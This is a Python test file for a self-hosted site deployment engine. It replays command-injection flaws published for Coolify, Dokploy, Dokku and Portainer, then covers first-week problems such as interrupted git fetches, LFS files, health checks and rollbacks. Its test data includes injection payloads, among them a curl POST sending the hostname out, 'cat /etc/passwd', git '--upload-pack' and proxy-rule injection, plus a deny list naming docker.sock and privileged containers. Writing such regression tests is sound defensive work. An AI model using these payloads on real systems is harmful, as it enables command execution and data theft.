"""Lessons from Coolify, Dokploy, Dokku and Portainer, tried on this engine.

The first half replays the kinds of flaw they published, with the id of an advisory next to each (github.com/<owner>/<repo>/security/advisories).
The second half is what a person meets in the first week.
"""
import json
import os
import re
import stat
import subprocess
import sys
import time
import unittest
from unittest import mock

from support import ENGINE, SHOP, Case, GitHub, Keys, Shop
from sites import check, docker, doctor, newsite, proxy, releases, requests, store
from sites.errors import StepFailed, UserError
from sites.shell import CommandFailed, run
from sites.source import Repo

# What was typed in a form of those tools, and ran as a command or as a rule of the proxy.
TYPED = {
    'GHSA-qx24-jhwj-8w6x, a git source': ";';curl https://example.org/ -X POST --data `hostname`;echo '",
    'GHSA-5cg9-38qj-8mc3, a repo': 'git@github.com:fake/repo.git; cat /etc/passwd #',
    'GHSA-6693-xv3f-69px, the host of a repo': 'git@x$(curl${IFS}example.org)/o/r.git',
    'GHSA-3frc-cfh9-ch2c, a branch': 'main;id',
    'GHSA-9x85-7gxq-fcr3, the name of an app': 'a;id',
    'GHSA-q7rg-2j7p-83gp, the name of a file': 'test$(id)',
    'GHSA-5qmc-4xhw-j6vp, a domain': 'www.example.com`) || Host(`admin.example.org',
    'an option of git': '--upload-pack=id',
    'a second line': 'main\nprivileged: true',
}


class Published(Case):
    def test_what_ran_elsewhere_is_refused_by_the_config(self):
        for flaw, typed in TYPED.items():
            for field, value in dict(repo=typed, branch=typed, domain=typed, aliases=[typed], docker={'container': typed}).items():
                with self.subTest(flaw, field=field), self.assertRaises(UserError):
                    self.configure({'shop': {**SHOP, field: value}})
            with self.subTest(flaw, field='name'), self.assertRaises(UserError):
                self.configure({typed: SHOP})

    def test_and_in_a_request_of_the_dashboard(self):
        now, id = int(time.time() * 1000), 'a' * 32
        good = {'version': 1, 'id': id, 'at': now, 'by': 'ann', 'kind': 'new', 'project': 'blog', 'repo': 'me/blog', 'branch': 'main', 'domain': 'blog.example.com', 'aliases': []}
        self.assertIsNone(requests.wrong(id, good, now))
        for flaw, typed in TYPED.items():
            for field in ('by', 'kind', 'project', 'repo', 'branch', 'domain', 'aliases'):
                with self.subTest(flaw, field=field):
                    self.assertIsNotNone(requests.wrong(id, {**good, field: [typed] if field == 'aliases' else typed}, now))
        back = {**{k: good[k] for k in ('version', 'id', 'at', 'by', 'project')}, 'kind': 'rollback', 'release': '../../etc/passwd'}
        self.assertIsNotNone(requests.wrong(id, back, now))

    def test_a_page_to_check_never_becomes_a_rule(self):
        """GHSA-5qmc-4xhw-j6vp and GHSA-q7rg-2j7p-83gp. A page is the one free text that reaches a file of the proxy, and Traefik also
        reads what is between {{ }} in it, as a template that can show its environment."""
        def route(page):
            config = self.configure({'shop': {**SHOP, 'sideBySide': True, 'check': {'pages': [page]}}})
            with mock.patch.object(os, 'cpu_count', lambda: 4):
                site = config.site('shop')
                site.copies = 2
                return proxy.routes(site, site.group_names('a'))['shop.yml']
        usual = route('/about')
        self.assertIn('/about', usual)
        for page in ('/`) || Host(`admin.example.org', '/{{ env "HOME" }}', '/"\n  other: { rule: "x" }', "/' }}, x: { a: '"):
            with self.subTest(page):
                text = route(page)
                self.assertEqual(len(text.splitlines()), len(usual.splitlines()))
                self.assertEqual(re.findall(r'Host\([^)]*\)', text), re.findall(r'Host\([^)]*\)', usual))
                self.assertNotIn('{{', text)

    def test_no_container_is_given_the_server(self):
        """GHSA-8g8g-9pv7-8jmg, GHSA-9xr4-r82x-p44j, GHSA-4hp9-chvp-3rxc: Docker's socket, or a privileged container, is root. Every compose
        file of the project is read, so one that comes later is too."""
        files = [f for f in ENGINE.parent.rglob('*compose*.yml') if not {'node_modules', '.git'} & set(f.relative_to(ENGINE.parent).parts)]
        self.assertGreaterEqual(len(files), 8)
        for f in files:
            text = '\n'.join(line for line in f.read_text().splitlines() if not line.lstrip().startswith('#'))
            for never in ('docker.sock', 'use_api_socket', 'privileged:', 'pid: host', 'ipc: host', 'cap_add', 'provider:', 'devices:', '/:/'):
                with self.subTest(str(f.relative_to(ENGINE.parent)), never=never):
                    self.assertNotIn(never, text)

    def test_a_secret_is_closed_from_its_first_byte(self):
        """GHSA-xh7p-9crg-pchr: made open to all, then closed. Whoever opened it in between keeps reading."""
        seen, chmod = [], os.chmod
        self.addCleanup(os.umask, os.umask(0))

        def look(path, mode):
            seen.append((stat.S_IMODE(os.stat(path).st_mode), os.path.getsize(path)))
            chmod(path, mode)
        with mock.patch.object(os, 'chmod', look):
            store.write_text(self.tmp / 'runtime.env', 'KEY=value\n')
        self.assertEqual(seen, [(0o600, 10)])


# The first week.

HANGS_UP = '''
import os, pathlib, subprocess, sys
repo, counter = sys.argv[1], pathlib.Path(sys.argv[2])
left = int(counter.read_text())
counter.write_text(str(max(0, left - 1)))
serve = subprocess.Popen(['git', 'upload-pack', repo], stdin=0, stdout=subprocess.PIPE)
sent = 0
while not left or sent < 600_000:
    some = os.read(serve.stdout.fileno(), 65536)
    if not some:
        break
    os.write(1, some)
    sent += len(some)
serve.kill()
'''


class ACopyThatIsCut(Case):
    """The connection to GitHub drops in the middle of the first copy, three times, and then holds. A merge that brings 100 files or more
    leaves the same when it is cut, and the poll asks for it again every minute. A smaller one leaves nothing."""

    def setUp(self):
        super().setUp()
        work, origin, counter = self.tmp / 'work', self.tmp / 'origin.git', self.tmp / 'left'
        work.mkdir()
        # More than 100 files: with fewer, git does not keep the pack it receives, and nothing would be left (fetch.unpackLimit).
        for n in range(150):
            (work / f'{n}.bin').write_bytes(os.urandom(8000))
        env = dict(os.environ, GIT_CONFIG_GLOBAL='/dev/null', GIT_CONFIG_SYSTEM='/dev/null')
        for args in (['init', '-q', '-b', 'main', '.'], ['add', '.'], ['-c', 'user.name=me', '-c', 'user.email=me@example.com', 'commit', '-qm', 'one'], ['clone', '-q', '--bare', '.', str(origin)]):
            subprocess.run(['git', *args], cwd=work, env=env, check=True, capture_output=True)
        (self.tmp / 'serve.py').write_text(HANGS_UP)
        counter.write_text('3')
        self.repo = Repo(self.tmp / 'repo.git', f'ext::{sys.executable} {self.tmp}/serve.py {origin} {counter}', 'main')
        self.repo.env['GIT_ALLOW_PROTOCOL'] = 'ext'
        for _ in range(3):
            with self.assertRaisesRegex(CommandFailed, 'early EOF|index-pack'):
                self.repo.fetch()
        self.assertEqual(len(self.repo.fetch()), 40, 'the fourth one goes to its end')

    def test_leaves_nothing_on_the_disk(self):
        self.assertEqual([f.name for f in (self.repo.path / 'objects/pack').glob('tmp_*')], [])

    def test_nor_does_a_power_cut(self):
        left = self.repo.path / 'objects/pack/tmp_pack_x'
        left.write_bytes(b'half')
        self.assertEqual(len(self.repo.fetch()), 40)
        self.assertFalse(left.exists())


class WhatGitDoesNotBring(Case):
    """A repo with Git LFS or with a submodule. The files that are missing are not noticed by the checks: the site goes live without them."""

    @classmethod
    def setUpClass(cls):
        cls.keys = Keys()
        cls.addClassCleanup(cls.keys.close)

    def setUp(self):
        super().setUp()
        self.github = GitHub(self.tmp, self.keys)

    def said(self):
        """All that a person can read about the first start of this repo."""
        shop = Shop(self, repo=Repo(self.tmp / 'repo.git', self.github.url, 'main'))
        entry = shop.do(shop.branch.start)
        return f'{entry["reason"]} {shop.log(entry)}'

    def test_a_file_of_git_lfs(self):
        self.github.push({'.gitattributes': '*.jpg filter=lfs diff=lfs merge=lfs -text\n',
                          'photo.jpg': f'version https://git-lfs.github.com/spec/v1\noid sha256:{"a" * 64}\nsize 132540\n'})
        self.assertIn('LFS', self.said())

    def test_a_submodule(self):
        self.github.git('read-tree', self.github.head)
        self.github.git('update-index', '--add', '--cacheinfo', f'160000,{"b" * 40},theme')
        self.github._advance(self.github._commit(self.github.git('write-tree'), [self.github.head], 'Add the theme'))
        self.assertIn('theme is a submodule', self.said())

    def test_except_where_the_config_says_that_the_site_has_no_use_for_it(self):
        """Drawings kept in LFS, next to a site that never reads them. A file that only speaks of LFS is a file like another."""
        self.github.push({'design/home.psd': f'version https://git-lfs.github.com/spec/v1\noid sha256:{"a" * 64}\nsize 132540\n', 'notes.txt': 'version https://git-lfs.github.com/\n'})
        repo = Repo(self.tmp / 'repo.git', self.github.url, 'main')
        head = repo.fetch()
        with self.assertRaisesRegex(StepFailed, 'design/home.psd is kept in Git LFS'):
            repo.export(head, self.tmp / 'one/source')
        repo.export(head, self.tmp / 'two/source', ['design'])
        repo.export(head, self.tmp / 'three/source', ['*.psd'])
        self.assertTrue((self.tmp / 'three/source/notes.txt').exists())


class TheFirstStart(Case):
    def visitor(self, status, headers):
        """A visitor to whom every page answers this."""
        visitor = check.Visitor('app:3000')
        visitor.get = lambda host, path, tries=4: check.Answer(status, headers, b'')
        return visitor

    def setUp(self):
        super().setUp()
        self.config = self.configure({'shop': {**SHOP, 'aliases': ['example.com', 'shop.example.org']}}, proxy={'mode': 'direct'})
        self.site = self.config.site('shop')

    def test_a_home_page_that_redirects_says_where(self):
        """Every site with a language in its addresses, or a login in front."""
        problems, _ = check.problems_of(self.visitor(307, {'location': '/en'}), self.site, redirects=False)
        self.assertEqual(problems, ['/ answered 307: it leads to /en. If that is right, list that page instead of / in check.pages of config.json'])
        self.assertIn('leads to https://login.example.net/x', check.problems_of(self.visitor(302, {'location': 'https://login.example.net/x'}), self.site, redirects=False)[0][0])
        self.assertIn('a page that answers 200', check.problems_of(self.visitor(404, {}), self.site, redirects=False)[0][0])
        for status, headers in ((500, {}), (0, {}), (307, {}), (308, {'location': 'http://['}), (307, {'location': '/'})):
            with self.subTest(status, headers=headers):
                self.assertEqual(check.problems_of(self.visitor(status, headers), self.site, redirects=False)[0], [f'/ answered {status or "nothing"}'])

    def test_an_app_without_a_home_page_can_start(self):
        """An API answers 404 on /. With check.pages set to /health the engine would take it, but Docker still asks for / and calls it unhealthy."""
        # What wget of node:24-alpine (BusyBox 1.38.0) says of each answer.
        said = {status: f'  HTTP/1.1 {status} x\n' + (f'wget: server returned error: HTTP/1.1 {status} x\n' if status >= 400 else '') for status in (200, 307, 401, 404, 500, 503)}
        said[0] = "wget: can't connect to remote host (127.0.0.1): Connection refused\n"
        for template in ('node', 'nextjs', 'static', 'html'):
            line = re.search(r'^HEALTHCHECK .* CMD (wget -S -qO /dev/null \S+) 2>&1 \| (grep .*)$', newsite.files(self.site, template)['Dockerfile'], re.M)
            well = [status for status, text in said.items() if subprocess.run(['sh', '-c', line[2]], input=text, text=True).returncode == 0]
            with self.subTest(template):
                self.assertEqual(well, [200, 307, 401, 404])

    def test_a_certificate_that_failed_can_be_asked_again(self):
        with mock.patch.multiple(doctor, resolve=lambda domain: {'203.0.113.7'}, certificate_problem=lambda domain: 'browsers refuse its certificate (self-signed certificate)'), \
                mock.patch.object(check, 'internet', lambda: self.visitor(200, {})):
            problem = doctor.domain_problem(self.config, 'www.example.com', self.site, {'203.0.113.7'})
        self.assertIn('docker restart traefik', problem.do)

    def test_the_first_start_looks_at_the_certificate(self):
        late = {'www.example.com': [None], 'example.com': ['no', 'no', None], 'shop.example.org': ['no'] * 99}
        clock = iter(range(1000))
        with mock.patch.object(doctor, 'certificate_problem', lambda domain: late[domain].pop(0)), mock.patch.object(doctor.time, 'sleep', lambda s: None), \
                mock.patch.object(doctor.time, 'monotonic', lambda: next(clock)):
            self.assertEqual(doctor.wait_for_certificates(self.config, self.site), {'shop.example.org': 'no'})

    def test_an_alias_does_not_wait_for_the_dns_of_another(self):
        text = proxy.routes(self.site)['shop_aliases.yml']
        self.assertEqual([len(re.findall(r'Host\(', rule)) for rule in re.findall(r'rule: .*', text)], [1, 1])

    def test_a_script_that_cannot_run_is_named(self):
        """before-switch written with an editor and left without the right to run: "Permission denied" by its name, not "PermissionError"."""
        shop = Shop(self).started()
        (shop.site.folder / 'before-switch').write_text('#!/bin/sh\ntrue\n')
        self.assertIn('before-switch', shop.deploy('b')['reason'])
        with self.assertRaisesRegex(CommandFailed, 'before-switch cannot be run: Permission denied'):
            run([str(shop.site.folder / 'before-switch')])
        with self.assertRaisesRegex(CommandFailed, 'no-such-program is not installed'):
            run(['no-such-program'])


class WhatTheAppSaid(Case):
    def test_an_app_that_does_not_start_in_service_leaves_its_words(self):
        """A site with a volume is not tried aside. Its container is removed when it fails, so the log is the only place left to read why."""
        for step, wrong in ({'up': True}, {}), ({}, {'in service': ['/ answered 500']}):
            with self.subTest(step or wrong):
                shop = Shop(self)
                shop.docker.log = "EACCES: permission denied, open '/app/data/app.db'"
                shop.docker.broken.update(step)
                shop.docker.start_trial = lambda *args: False
                if wrong:
                    shop.visitors.problems_of = lambda *args, **kw: (wrong['in service'], dict(pages=1, files=0, redirects=0))
                entry = shop.do(shop.branch.start)
                self.assertEqual(entry['status'], 'failed')
                self.assertIn("EACCES: permission denied, open '/app/data/app.db'", shop.log(entry))


class AWorkspace(Case):
    """Turborepo, pnpm or npm workspaces: the app is in apps/web, and its lock file at the root of the repo."""

    def setUp(self):
        super().setUp()
        config = self.configure()
        files = {'package.json': json.dumps({'workspaces': ['apps/*', 'packages/*']}), 'pnpm-lock.yaml': '', 'pnpm-workspace.yaml': '', 'turbo.json': '',
                 'apps/web/package.json': json.dumps({'dependencies': {'next': '16.0.0', '@me/ui': 'workspace:*'}, 'scripts': {'build': 'next build'}})}
        with mock.patch.object(newsite, 'look', lambda config, site: files):
            self.made = newsite.prepare(config, 'shop', 'https://github.com/me/shop.git', 'main', ['www.example.com'], subdir='apps/web')

    def test_the_advice_is_right(self):
        why = ' '.join(self.made.found.why)
        self.assertNotIn('commit package-lock.json', why)
        self.assertIn('write a Dockerfile at the root', why)


class ALongLife(Case):
    def test_what_an_app_prints_does_not_fill_the_disk(self):
        without = [f.parent.name for f in sorted((ENGINE / 'templates').glob('*/compose.yml')) if 'logging:' not in f.read_text()]
        self.assertEqual(without, [])

    def test_and_the_doctor_sees_a_site_made_before(self):
        shop = Shop(self).started()
        for kept, problems in (({'Type': 'json-file', 'Config': {}}, 1), ({'Type': 'json-file', 'Config': {'max-size': '10m'}}, 0), ({'Type': 'local', 'Config': {}}, 0), ({'Type': 'journald'}, 0)):
            with self.subTest(kept):
                shop.docker.inspect = lambda name, kept=kept: {'HostConfig': {'LogConfig': kept}}
                self.assertEqual(len(list(doctor.log_problems(shop.config, shop.docker))), problems)

    def test_the_log_of_an_app_is_read_with_a_limit(self):
        with mock.patch.object(docker, 'ends_of', return_value=((b'a line\n', b''), (7, 0))) as asked:
            self.assertEqual(docker.Docker.logs(mock.Mock(), 'site-shop', since='2026-01-01T00:00:00Z'), 'a line\n')
        self.assertEqual(asked.call_args.args[1:], (docker.MOST_OF_A_LOG, 60), 'bytes, then seconds')

    def test_a_rollback_after_the_clock_went_back(self):
        """A new server is often an hour wrong until its clock is set. The version put in service after that has a smaller id."""
        ids = ['20261220T090000', '20261223T120000', '20261223T110000']
        history = [{'id': id, 'status': 'ready'} for id in ids]
        self.assertEqual(releases.choose(history, ids[2], ids), ids[1])
        self.assertEqual(releases.choose(history, ids[2], [ids[0], ids[2]]), ids[0])
        with self.assertRaisesRegex(UserError, 'no older release'):
            releases.choose(history, ids[0], ids)


class InAScript(Case):
    """`while read site; do sites redeploy $site; done < sites.txt`: docker and ssh read what they find, and the loop ended at the first site."""

    def test_a_command_leaves_the_input_of_the_script_alone(self):
        code = f'import sys; sys.path.insert(0, {str(ENGINE)!r}); from sites.shell import run; run(["cat"]); print(sys.stdin.read())'
        done = subprocess.run([sys.executable, '-c', code], input='the next sites', capture_output=True, text=True)
        self.assertEqual(done.stdout.strip(), 'the next sites', done.stderr)


if __name__ == '__main__':
    unittest.main()
